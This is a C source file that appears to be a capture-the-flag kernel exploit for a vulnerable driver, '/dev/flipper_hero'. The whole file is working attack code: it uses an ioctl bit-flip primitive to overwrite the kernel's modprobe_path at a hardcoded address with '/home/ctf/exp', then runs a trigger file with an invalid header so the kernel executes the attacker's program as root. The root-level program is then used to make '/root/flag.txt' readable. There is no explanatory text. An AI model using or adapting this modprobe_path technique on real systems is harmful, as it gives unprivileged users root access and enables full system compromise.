#define _GNU_SOURCE
#include <assert.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <stdint.h>
#include <pthread.h>
#include <sys/msg.h>
#include <sys/shm.h>
#include <sys/types.h>
#include <sys/xattr.h>
#include <sys/ioctl.h>
#include <linux/capability.h>
#include <linux/types.h>

typedef uint8_t u8;
typedef uint16_t u16;
typedef uint32_t u32;
typedef uint64_t u64;

typedef int8_t i8;
typedef int16_t i16;
typedef int32_t i32;
typedef int64_t i64;

#define DEBUG
#ifdef DEBUG
#define errExit(msg)        \
    do                      \
    {                       \
        perror(msg);        \
        exit(EXIT_FAILURE); \
    } while (0)
#define WAIT()                \
    do                        \
    {                         \
        puts("[WAITING...]"); \
        getchar();            \
    } while (0)

#define logOK(msg, ...) dprintf(2, "[+] " msg "\n", ##__VA_ARGS__);
#define logInfo(msg, ...) dprintf(2, "[*] " msg "\n", ##__VA_ARGS__);
#define logErr(msg, ...) dprintf(2, "[!] " msg "\n", ##__VA_ARGS__);
#else
#define errExit(...) \
    do               \
    {                \
    } while (0)

#define WAIT(...) errExit(...)
#define logOK(...) errExit(...)
#define logInfo(...) errExit(...)
#define logErr(...) errExit(...)
#endif

u64 user_ip;
u64 user_cs;
u64 user_rflags;
u64 user_sp;
u64 user_ss;

int get_flag()
{
    if (getuid())
        return 0;
    system("chmod 777 /root/flag.txt");
    return 1;
}

i32 Magic = 0x13370001;
i64 fd;
i64 payload[2];

//0xffffffffc0201045
u64 modprobe_path = 0xffffffff82dd4940;
char * current = "/sbin/modprobe";
char * target = "/home/ctf/exp\x00";

void XOR(int val, u64 addr)
{
    payload[0] = addr;
    payload[1] = 0;
    while(val)
    {
        if(val & 1)
            ioctl(fd, Magic, payload);
        payload[1]++;
        val >>= 1;
    }
}

void overwrite()
{
    for(int i = 0; i < strlen(target) + 1; i++)
    {
        char a = current[i];
        char b = target[i];
        if(a != b)
            XOR(a ^ b, modprobe_path + i);
    }
}

int main(int argc, char **argv, char **envp)
{
    if(get_flag())
        exit(0);
    fd = open("/dev/flipper_hero", 2);
    if(fd <= 0)
    {
        printf("Can't open!");
        exit(0);
    }
    system("echo -ne '\xff\xff\xff\xff' > /home/ctf/trigger");
    system("chmod +x /home/ctf/trigger");
    overwrite();
    system("/home/ctf/trigger");
    close(fd);
    exit(0);
}
